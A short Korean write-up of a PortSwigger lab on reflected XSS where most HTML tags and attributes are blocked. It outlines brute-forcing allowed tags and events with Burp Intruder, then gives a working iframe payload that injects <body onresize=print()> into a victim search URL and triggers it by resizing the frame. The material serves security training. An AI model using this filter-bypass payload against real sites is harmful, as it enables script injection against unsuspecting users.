# 대부분의 태그와 속성이 차단된 HTML 컨텍스트의 Reflected XSS

- 원문: [Lab](https://portswigger.net/web-security/cross-site-scripting/contexts/lab-html-context-with-most-tags-and-attributes-blocked)
- 난이도: 🟡 중급

> 실제 라이브 인스턴스에서 직접 푼 기록이 아니라, 랩의 동작 방식을 바탕으로 정리한 풀이입니다.
> 테이블·컬럼명, 컬럼 수, 차단 목록 등 구체적인 값은 인스턴스마다 다를 수 있으니 직접 확인하며 맞추세요.

## 목표

대부분의 태그·속성이 차단됨. 허용되는 태그/이벤트를 찾아 공격.

## 풀이

1. Burp Intruder로 허용 태그, 그다음 허용 이벤트를 브루트포스.
2. 보통 `<body>` + `onresize`가 통한다. iframe으로 전달:

```
<iframe src="https://VICTIM/?search=<body onresize=print()>" onload=this.style.width='100px'></iframe>
```

## 포인트

- "무엇이 허용되는가"를 먼저 찾는 것이 핵심. 이벤트 트리거를 iframe 리사이즈로 유발.
